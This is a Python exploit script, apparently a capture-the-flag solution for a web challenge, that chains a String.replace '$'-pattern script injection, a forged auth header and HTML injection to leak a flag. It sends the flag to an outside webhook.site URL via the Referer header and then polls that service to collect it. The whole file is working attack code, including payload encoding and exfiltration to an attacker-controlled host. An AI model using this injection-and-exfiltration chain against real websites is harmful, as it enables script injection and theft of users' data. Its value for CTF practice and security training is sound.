#!/usr/bin/env python3
"""
Nomad Notes (HTB) — reference exploit
Author: tac3t (https://github.com/tac3t)

Chain:
  1. /postcard?secret= -> String.replace replacement-pattern expansion (`$`)
     injects code into the CSP-nonce'd inline script.
  2. Injected JS fetch()es /report from the bot (loopback) with an Origin and
     a spoofed x-carta-auth-key header -> privileged branch.
  3. Privileged branch visits /destinations?name=<header>&flag=<FLAG>; the
     unescaped name injection sets an unsafe-url referrer + meta refresh, so
     the callback receives the flag in the Referer header.

Usage:
  TARGET=http://<challenge>:<port> \
  WEBHOOK=https://webhook.site/<uuid>/flagleak \
  python3 solve.py

WEBHOOK must be an HTTP(S) URL you control/log. If it is a webhook.site URL,
the script polls the webhook.site API and prints the decoded flag.
"""
import json
import os
import re
import sys
import time
import urllib.parse
import urllib.request

TARGET = os.environ.get("TARGET", "http://127.0.0.1:3000").rstrip("/")
WEBHOOK = os.environ.get("WEBHOOK", "").rstrip("/")

if not WEBHOOK:
    sys.exit("usage: WEBHOOK=https://your-callback/flagleak TARGET=http://host:port python3 solve.py")


def urlencode(s):
    return urllib.parse.quote(s, safe="")


def js_template_string(s):
    """Encode a runtime string for a JS template literal.

    The value is inserted by renderTemplate() through escape() + String.replace,
    so we must avoid raw & < > " ' (escaped by the app) and any `$` replacement
    pattern. Backtick template literals + \\xNN escapes keep the generated JS
    source free of those characters while producing the exact runtime string.
    """
    out = []
    for ch in s:
        o = ord(ch)
        if ch == "\\":
            out.append("\\\\")
        elif ch == "`":
            out.append("\\x60")
        elif ch == "$":
            out.append("\\x24")
        elif ch == '"':
            out.append("\\x22")
        elif ch == "'":
            out.append("\\x27")
        elif ch == "<":
            out.append("\\x3c")
        elif ch == ">":
            out.append("\\x3e")
        elif ch == "&":
            out.append("\\x26")
        elif 32 <= o < 127:
            out.append(ch)
        else:
            out.append("\\x%02x" % o)
    return "".join(out)


def stage2_payload():
    """HTML injected into the privileged /destinations visit."""
    return (
        '</title><meta name="referrer" content="unsafe-url">'
        f'<meta http-equiv="refresh" content="0;url={WEBHOOK}">'
    )


def stage1_secret():
    """Value of ?secret= that executes JS in the CSP-trusted script."""
    code = (
        "fetch(`/report`,{method:`POST`,"
        "headers:{[`x-carta-auth-key`]:`" + js_template_string(stage2_payload()) + "`,"
        "[`content-type`]:`application/x-www-form-urlencoded`},"
        "body:`path=destinations`})"
    )
    # $` expands to the line prefix, which ends with a quote and closes the
    # JS string; // comments out the template's trailing `";`
    return "$`;" + code + "//"


def trigger():
    data = urllib.parse.urlencode({"path": "postcard?secret=" + urlencode(stage1_secret())}).encode()
    req = urllib.request.Request(TARGET + "/report", data=data, method="POST")
    with urllib.request.urlopen(req, timeout=30) as r:
        return r.status


def webhook_token(url):
    m = re.match(r"https?://webhook\.site/([0-9a-fA-F-]{36})(?:/|$)", url)
    return m.group(1) if m else None


def poll_flag(token, path_hint, timeout=90):
    api = f"https://webhook.site/token/{token}/requests?sorting=newest"
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            with urllib.request.urlopen(api, timeout=20) as r:
                data = json.load(r)
        except Exception:
            data = {}
        for req in data.get("data", []):
            if path_hint and path_hint not in req.get("url", ""):
                continue
            referer = (req.get("headers", {}).get("referer") or [""])[0]
            m = re.search(r"flag=([^&]+)", referer)
            if m:
                return urllib.parse.unquote(m.group(1))
        time.sleep(2)
    return None


if __name__ == "__main__":
    print("[*] target :", TARGET)
    print("[*] webhook:", WEBHOOK)
    print("[*] triggering bot (POST /report -> postcard?secret=<stage1>)...")
    print("[*] /report status:", trigger())

    token = webhook_token(WEBHOOK)
    if token:
        print("[*] polling webhook.site for the callback...")
        flag = poll_flag(token, urllib.parse.urlparse(WEBHOOK).path)
        if flag:
            print("[+] FLAG:", flag)
        else:
            print("[-] no flag yet; open your webhook.site dashboard and check the Referer")
    else:
        print("[*] wait for a callback; the flag is in its Referer header")
